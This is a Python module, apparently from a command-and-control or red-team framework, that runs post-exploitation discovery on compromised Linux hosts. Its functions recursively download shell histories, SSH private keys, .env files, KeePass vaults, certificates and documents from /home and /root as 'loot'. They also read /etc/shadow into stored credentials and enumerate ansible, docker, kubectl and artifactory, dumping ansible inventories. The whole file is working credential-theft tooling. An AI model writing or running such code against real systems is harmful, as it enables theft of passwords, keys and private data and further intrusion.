"""
Linux discovery operations: collect interesting files, tool checks, shadow.

Each public function is a standalone entry point callable from action_runner
via python_module command type.
"""

import os

from .base import BaseOperation, save_loot_file, extract_download_data

# File patterns to collect (matching escalator.sh collect_mode)
_COLLECT_NAMES = {
    ".bash_history", ".zsh_history",
    ".bashrc", ".zshrc",
    ".bash_profile", ".zprofile", ".profile",
    ".bash_aliases", ".zsh_aliases",
    "known_hosts", "authorized_keys",
}

_COLLECT_EXTENSIONS = {
    ".txt", ".log", ".conf",
    ".pdf", ".xls", ".xlsx", ".doc", ".docx", ".kdbx",
    ".pem", ".key", ".pub", ".p12", ".pfx", ".gpg", ".asc",
}

# SSH key file patterns (id_*, *_rsa, *_dsa, *_ecdsa, *_ed25519 and .pub)
_SSH_KEY_PATTERNS = {"id_rsa", "id_dsa", "id_ecdsa", "id_ed25519"}

# Skip directories that are noise
_SKIP_DIRS = {".", "..", ".cache", ".local", "node_modules", ".npm", ".cargo",
              ".rustup", "__pycache__", ".git", ".vscode", "snap"}

# Max file size (10MB default)
_MAX_FILE_SIZE = 10 * 1024 * 1024


def _should_collect(filename: str) -> bool:
    """Check if a file should be collected based on its name or extension."""
    if filename in _COLLECT_NAMES:
        return True
    _, ext = os.path.splitext(filename)
    if ext.lower() in _COLLECT_EXTENSIONS:
        return True
    # SSH key patterns: id_*, *_rsa, *_dsa, *_ecdsa, *_ed25519 (and .pub)
    name_lower = filename.lower()
    if name_lower.startswith("id_"):
        return True
    for pattern in ("_rsa", "_dsa", "_ecdsa", "_ed25519"):
        if name_lower.endswith(pattern) or name_lower.endswith(pattern + ".pub"):
            return True
    # .env files
    if name_lower.endswith("env") or name_lower == ".env":
        return True
    return False


async def collect_interesting_files(op_id: str, session_id: str, params: dict):
    """Recursively find and download interesting files from /home and /root.

    Matches the file patterns from escalator.sh collect_mode:
    shell histories, rc files, configs, documents, SSH keys, credentials.
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    max_size = int(params.get("max_file_size_mb", 10)) * 1024 * 1024
    collected = 0

    for search_path in ["/home", "/root"]:
        try:
            op.log_cmd("ls", search_path)
            ls_result = await session.ls(search_path)
            if not ls_result or not ls_result.Files:
                op.log(f"{search_path} not accessible or empty", level="debug")
                continue
        except Exception:
            op.log(f"{search_path} not accessible", level="debug")
            continue

        count = await _recursive_collect_linux(session, op, search_path, max_size, depth=0, max_depth=5)
        collected += count

    op.log(f"File collection completed ({collected} files downloaded)")


async def _recursive_collect_linux(session, op, path: str, max_size: int, depth: int, max_depth: int) -> int:
    """Recursively list directories and download matching files. Returns count of files collected."""
    if depth > max_depth:
        return 0

    try:
        ls_result = await session.ls(path)
    except Exception:
        return 0

    if not ls_result or not ls_result.Files:
        return 0

    collected = 0
    file_names = set()
    files_by_name = {}
    for entry in ls_result.Files:
        if entry.IsDir:
            if entry.Name in _SKIP_DIRS:
                continue
            child_path = f"{path}/{entry.Name}"
            collected += await _recursive_collect_linux(session, op, child_path, max_size, depth + 1, max_depth)
        else:
            file_names.add(entry.Name)
            files_by_name[entry.Name] = entry

    # Build set of files to collect: explicit matches + companion private keys
    # (if "foo.pub" exists, also grab "foo" — likely an SSH keypair)
    to_collect = set()
    for name, entry in files_by_name.items():
        if entry.Size <= 0 or entry.Size > max_size:
            continue
        if _should_collect(name):
            to_collect.add(name)
            # If this is a .pub file, also grab the companion private key
            if name.endswith(".pub"):
                priv_name = name[:-4]
                if priv_name in files_by_name and files_by_name[priv_name].Size > 0:
                    to_collect.add(priv_name)

    for name in to_collect:
        remote_full = f"{path}/{name}"
        try:
            op.log_cmd("download", remote_full)
            dl = await session.download(remote_full)
            raw = extract_download_data(dl)
            if raw:
                safe_name = name.replace("/", "_")
                local = save_loot_file(op.op_id, op.session_id, safe_name, raw)
                op.store_loot(
                    "file",
                    remote_full,
                    file_path=local,
                    remote_path=remote_full,
                    size_bytes=len(raw),
                )
                op.log(f"Downloaded: {remote_full} ({len(raw)} bytes)")
                collected += 1
        except Exception as e:
            op.log(f"Failed to download {remote_full}: {e}", level="debug")

    return collected


async def collect_shadow(op_id: str, session_id: str, params: dict):
    """Try to read /etc/shadow (requires root)."""
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    try:
        op.log_cmd("download", "/etc/shadow")
        dl = await session.download("/etc/shadow")
        raw = extract_download_data(dl)
        if raw:
            local = save_loot_file(op.op_id, op.session_id, "shadow", raw)
            op.store_loot(
                "credentials",
                "/etc/shadow",
                file_path=local,
                remote_path="/etc/shadow",
                size_bytes=len(raw),
            )
            op.log(f"/etc/shadow collected ({len(raw)} bytes)")
            text = raw.decode("utf-8", errors="replace")
            op.log_output(text, header="download -- /etc/shadow")
        else:
            op.log("/etc/shadow is empty or not readable", level="warn")
    except Exception as e:
        op.log(f"Could not read /etc/shadow: {e}", level="warn")


async def collect_tool_checks(op_id: str, session_id: str, params: dict):
    """Check for specific tools and services (ansible, artifactory, docker, etc.).

    Matches escalator.sh tool discovery logic.
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    output_lines = []

    # Check for ansible
    try:
        op.log("[*] Checking for ansible...")
        result = await session.execute("/bin/sh", ["-c", "command -v ansible && ansible --version"], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_lines.append("=== Ansible Found ===")
            output_lines.append(stdout.strip())
            output_lines.append("")

            # Check ansible inventory
            for cfg_path in ["/etc/ansible/hosts", "$HOME/.ansible.cfg"]:
                try:
                    r = await session.execute("/bin/cat", [cfg_path], output=True)
                    content = r.Stdout.decode("utf-8", errors="replace") if r.Stdout else ""
                    if content.strip():
                        output_lines.append(f"--- {cfg_path} ---")
                        output_lines.append(content.strip())
                        output_lines.append("")
                except Exception:
                    pass
        else:
            output_lines.append("ansible: Not found")
    except Exception:
        output_lines.append("ansible: Not found")

    # Check for artifactory
    try:
        op.log("[*] Checking for artifactory...")
        result = await session.execute("/bin/sh", ["-c", "command -v artifactoryctl 2>/dev/null && artifactoryctl --version 2>&1 || true"], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_lines.append("=== Artifactoryctl Found ===")
            output_lines.append(stdout.strip())
            output_lines.append("")

        # Check for artifactory processes
        result = await session.execute("/bin/sh", ["-c", "ps aux | grep -i artifactory | grep -v grep"], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_lines.append("--- Artifactory Processes ---")
            output_lines.append(stdout.strip())
            output_lines.append("")
    except Exception:
        pass

    # Check for docker
    try:
        op.log("[*] Checking for docker...")
        result = await session.execute("/bin/sh", ["-c", "command -v docker 2>/dev/null && docker --version 2>&1 && docker ps 2>&1 || true"], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_lines.append("=== Docker ===")
            output_lines.append(stdout.strip())
            output_lines.append("")
    except Exception:
        pass

    # Check for kubectl
    try:
        op.log("[*] Checking for kubectl...")
        result = await session.execute("/bin/sh", ["-c", "command -v kubectl 2>/dev/null && kubectl version --client 2>&1 || true"], output=True)
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        if stdout.strip():
            output_lines.append("=== kubectl ===")
            output_lines.append(stdout.strip())
            output_lines.append("")
    except Exception:
        pass

    if output_lines:
        content = "\n".join(output_lines)
        local = save_loot_file(op.op_id, op.session_id, "tool_checks.txt", content.encode())
        op.store_loot(
            "enumeration",
            "Tool Checks",
            file_path=local,
            description="Installed tools and services check",
            size_bytes=len(content),
        )
        op.log(f"Tool checks completed ({len(content)} bytes)")
        display = content[:102400]
        if len(content) > 102400:
            display += f"\n\n[... truncated, {len(content):,} bytes total — see Results for full output]"
        op.log_output(display, header="execute -- tool checks")
    else:
        op.log("No tools found", level="warn")
